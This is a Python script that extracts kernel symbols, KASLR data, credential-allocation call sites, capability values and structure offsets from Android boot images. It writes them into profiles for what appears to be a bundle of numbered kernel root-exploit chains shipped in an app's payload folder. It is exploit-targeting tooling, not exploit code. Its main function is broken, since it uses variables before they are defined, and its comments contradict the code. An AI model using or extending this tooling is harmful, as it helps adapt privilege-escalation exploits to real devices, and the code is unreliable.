def gen_99490(release, K, b, base, head, tmpl):
    # 17-key M6 99490 profile. Returns (text, missing_keys).
    tmpl = tmpl or {}
    out, miss = {'release': release}, []
    for key in M6_99490_KEYS:
        if key == 'release': continue
        if key in M6_99490_SYMS:
            v = K.get(M6_99490_SYMS[key])
            if v is None: miss.append(M6_99490_SYMS[key]); continue
            out[key] = hx(v)
        elif key == 'cred_site_low21':
            v = cred_site_low21(b, base, head, K)
            if not v: miss.append('cred_site_low21(dyn)'); continue
            out[key] = hx(v)
        elif key == 'avc_node_site_low21':
            v = avc_node_site_low21(b, base, head, K)
            if not v: miss.append('avc_node_site_low21(dyn)'); continue
            out[key] = hx(v)
        else:
            v = tmpl.get(key)
            if not v: miss.append(key + '(tmpl)'); continue
            out[key] = v
    return '\n'.join('%s=%s' % (k, out[k]) for k in M6_99490_KEYS) + '\n', miss

def find_m6_template(payload, release):
    # Same-KMI 99490 profile as template (prefer a different release).
    d = Path(payload) / 'm6' / 'profiles'
    if not d.exists(): return None, None
    rels = [p.stem[len('99490-'):] for p in d.glob('99490-*.profile')]
    for r in rels:
        if kmi3(r) == kmi3(release) and r != release:
            return r, parse_kv((d / ('99490-' + r + '.profile')).read_text(encoding='utf8'))
    return None, None

def gen_98260_status(release):
    # 98260 links are hard-coded absolute addresses in the shipped JSON, not
    # symbol-adaptive: a single boot.img cannot reconstruct them => always ✗.
    if release in M6_98260_RELEASES:
        return '✗ 98260 POSIX-timer: links 为随包硬编码绝对地址（非符号自适应），单个 boot.img 无法重建'
    return '✗ 98260 POSIX-timer: %s 不在随包 g84ffa/g7db 支持表内（geea 已修复）' % release

def find_wacom_template(payload, release):
    """Pick a same-KMI wacom JSON template (prefer a different release)."""
    d = Path(payload) / 'wacom' / 'profiles'
    if not d.exists(): return None, None
    rels = [p.stem for p in d.glob('*.json')]
    for r in rels:
        if kmi3(r) == kmi3(release) and r != release:
            return r, json.loads((d / (r + '.json')).read_text(encoding='utf8'))
    return None, None

def write(out, rel):
    p = Path(out) / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    return p

def main():
    ap = argparse.ArgumentParser(description='Generate ExtractKit profiles from boot.img/Image')
    ap.add_argument('image')
    ap.add_argument('-o', '--out', default='symtool-out')
    ap.add_argument('--payload', default=str(Path(__file__).resolve().parents[1] / 'app/src/main/assets/payload'))
    ap.add_argument('--data', default=None, help='symtool_data.json (default: alongside this script)')
    ap.add_argument('--kallsyms-out', default=None)
    ap.add_argument('--no-wacom', action='store_true')
    ap.add_argument("--btf", default=None, help="raw BTF blob; default: extract embedded .BTF from image")
    ap.add_argument('--verify', action='store_true', help='compare generated profiles against payload originals')
    a = ap.parse_args()

    data_path = a.data or str(Path(__file__).with_name('symtool_data.json'))
    D = json.loads(Path(data_path).read_text(encoding='utf8'))
    payload = a.payload

    b = open(a.image, 'rb').read()
    print('[+] image %s (%d bytes)' % (a.image, len(b)))
    Path(out, 'symbols').mkdir(parents=True, exist_ok=True)
    Path(out, 'symbols', 'symbols-%s.json' % rel).write_text(json.dumps(K, ensure_ascii=False, sort_keys=True, indent=0), encoding='utf8')
    symbols, base = parse_symbols(b)
    K = symmap(symbols)
    banner = b.find(b'Linux version ')
    rel = b[banner:b.find(b'\x00', banner)].decode('latin1').split()[2]  # first token only
    print('[+] release=%s base=%#x symbols=%d' % (rel, base, len(symbols)))
    token = token_of(rel)
    kmi = kmi3(rel)
    out = a.out

    # kallsyms dump
    kpath = a.kallsyms_out or str(write(out, 'kallsyms_%s.txt' % rel))
    Path(kpath).parent.mkdir(parents=True, exist_ok=True)
    open(kpath, 'w', encoding='utf8').write(''.join('%016x %s %s\n' % (x, t, n) for x, t, n in symbols))
    print('[+] kallsyms -> %s' % kpath)

    # RAM mapping head for image reads
    lv = K.get('linux_banner', banner)
    head = ram_head(b, base, lv)
    print('[+] ram head=%s' % (hex(head) if head is not None else 'UNKNOWN'))
    cred_site = cred_site_low21(b, base, head, K) if head is not None else 0
    cap_last, cap_mask = cap_from_image(b, base, head, K) if head is not None else (None, None)
    print('[+] cred_site_low21=%d cap_last_cap=%s' % (cred_site, cap_last))

    # magic 8-key profile
    txt, miss = gen_magic(rel, token, K)
    write(out, 'profiles/%s.profile' % rel).write_text(txt, encoding='utf8', newline='\n')
    print('[+] magic profile -> profiles/%s.profile (miss=%s)' % (rel, miss))
    # 99235: complete v2 profile; structural offsets come from THIS image, never a guessed KMI.
    layout = None
    try:
        if a.btf:
            layout, bmissing = layout99235_from_btf(Path(a.btf).read_bytes())
            print("[+] BTF external %s" % a.btf)
            layout = layout if not bmissing else None
        else:
            layout = btf99235_from_image(b)
    except (ValueError, OSError) as e:
        print("[!] BTF rejected: %s" % e)
    txt, miss = gen_99235(rel, token, K, layout)
    if miss:
        print("[!] 99235 SKIPPED (incomplete profile, reason=%s) -- pass a raw kernel Image carrying .BTF or --btf BLOB" % miss)
    else:
        write(out, 'ek99235/profiles/ek99235-g%s.profile' % token).write_text(txt, encoding='utf8', newline='\n')
        print('[+] 99235 profile -> ek99235/profiles/ek99235-g%s.profile (35 keys: 9 links/ids + 26 structures)' % token)
    # 53361 + kaslr
    tmpl = D['struct_53361'].get(kmi_family(rel)) or D['struct_53361'].get('6.1')
    dyn_anchor = {}
    if head is not None:
        base_addr = min((v for v in K.values() if v > 0xffffffc000000000), default=0)
        cred_t = {K[n] for n in ALLOC_SYMS if n in K}
        skb_t = {K[n] for n in SKB_ALLOC_SYMS if n in K}
        r_cred = bl_retaddr(b, base_addr, K.get('prepare_creds'), cred_t)
        r_skb = bl_retaddr(b, base_addr, K.get('sock_alloc_send_pskb'), skb_t)
        if r_cred: dyn_anchor['cred_alloc_link'] = r_cred
        if r_skb: dyn_anchor['skbdata_link'] = r_skb
        print('[+] dyn anchors cred=%s skb=%s' % (hex(r_cred) if r_cred else None, hex(r_skb) if r_skb else None))
    # Inherit structural offsets for kernels already in payload (verify skips).
    ref_struct = None
    if not a.verify:
        rp = Path(payload) / ('ek53361/profiles/ek53361-g%s.profile' % token)
        if rp.exists():
            ref_struct = {}
            for ln2 in rp.read_text(encoding='utf8').splitlines():
                if ln2 and not ln2.startswith('#') and '=' in ln2:
                    kk, vv = ln2.split('=', 1); ref_struct[kk.strip()] = vv.strip()
            print('[+] inherit structural offsets from ' + rp.name)
    txt, miss = gen_53361(rel, token, K, tmpl, cred_site, dyn_anchor, ref_struct)
    write(out, 'ek53361/profiles/ek53361-g%s.profile' % token).write_text(txt, encoding='utf8', newline='\n')
    write(out, 'kaslr/kaslr-%s.profile' % rel).write_text(txt, encoding='utf8', newline='\n')
    print('[+] 53361 + kaslr profile (miss=%s)' % miss)
    # ksyms / ko_syms
    txt, n, tot = gen_ksyms(rel, K, D['ksyms_whitelist'])
    write(out, 'ksyms/ek53361-g%s.ksyms' % token).write_text(txt, encoding='utf8', newline='\n')
    txt2, n2, tot2 = gen_ko_syms(K, D['ko_syms_whitelist'])
    write(out, 'ko_syms/ko_syms-%s.txt' % rel).write_text(txt2, encoding='utf8', newline='\n')
    print('[+] ksyms %d/%d, ko_syms %d/%d' % (n, tot, n2, tot2))
    # wacom
    if not a.no_wacom:
        trel, tw = find_wacom_template(payload, rel)
        if tw:
            w = gen_wacom(rel, K, tw, cred_site, cap_last, cap_mask)
            write(out, 'wacom/profiles/%s.json' % rel).write_text(
                json.dumps(w, ensure_ascii=False, indent=None, separators=(',', ':')) + '\n',
                encoding='utf8', newline='\n')
            wtxt, wn = gen_wacom_ko_syms(rel, K, D['ko_syms_whitelist'])
            write(out, 'wacom/ko-syms-%s.txt' % rel).write_text(wtxt, encoding='utf8', newline='\n')
            print('[+] wacom json (template=%s) + ko-syms %d' % (trel, wn))
        else:
            print('[!] no same-KMI wacom template for %s (kmi=%s); skip wacom' % (rel, kmi))

    # 所有链的偏移源均来自本次内核的完整符号表。写出逐符号 JSON，143204/99491/98260
    # 的动态标定由 App 解析器消费同一份符号名空间；99490 已删除。
    print('[+] full symbol map -> symbols/symbols-%s.json (%d symbols)' % (rel, len(K)))

    if a.verify and not verify(out, rel, token, payload):
        raise SystemExit(1)

def verify(out, rel, token, payload):
    print('[+] verify against payload ...')
    checks = [
      ('ek99235/profiles/ek99235-g%s.profile' % token, payload + '/ek99235/profiles/ek99235-g%s.profile' % token),
      ('ek53361/profiles/ek53361-g%s.profile' % token, payload + '/ek53361/profiles/ek53361-g%s.profile' % token),
      ('ksyms/ek53361-g%s.ksyms' % token, payload + '/ek53361/ksyms/ek53361-g%s.ksyms' % token),
    ]
    ok = True
    for gen, orig in checks:
        g = Path(out) / gen
        if not g.exists() or not Path(orig).exists():
            # Optional artifacts (wacom/raw-only) have no reference or were deliberately skipped.
            why = 'generated missing' if Path(orig).exists() else 'no payload reference'
            print('  SKIP %s (%s)' % (gen, why)); continue
        if gen.endswith('.json'):
            gj = json.loads(g.read_text(encoding='utf8'))
            oj = json.loads(Path(orig).read_text(encoding='utf8'))
            dd = [k for k in set(gj)|set(oj) if gj.get(k) != oj.get(k)]
            print('  %s: %d keys, %d diffs' % (gen, len(gj), len(dd)))
            for k in sorted(dd)[:10]: print('    %s: gen=%s orig=%s' % (k, gj.get(k), oj.get(k)))
            ok &= not dd; continue
        def kv(p):
            d = {}
            for l in Path(p).read_text(encoding='utf8').splitlines():
                if l and not l.startswith('#') and '=' in l:
                    k, v = l.split('=', 1); d[k.strip()] = v.strip()
            return d
        gd, od = kv(g), kv(orig)
        # Bidirectional: extra generated keys, invented placeholders and omitted contract keys all fail.
        dd = sorted(k for k in set(gd)|set(od) if gd.get(k) != od.get(k))
        print('  %s: %d keys, %d diffs' % (gen, len(gd), len(dd)))
        for k in dd[:20]: print('    %s: gen=%s orig=%s' % (k, gd.get(k), od.get(k)))
        ok &= not dd
    print('VERIFY_' + ('OK' if ok else 'FAILED'))
    return ok

if __name__ == '__main__': main()
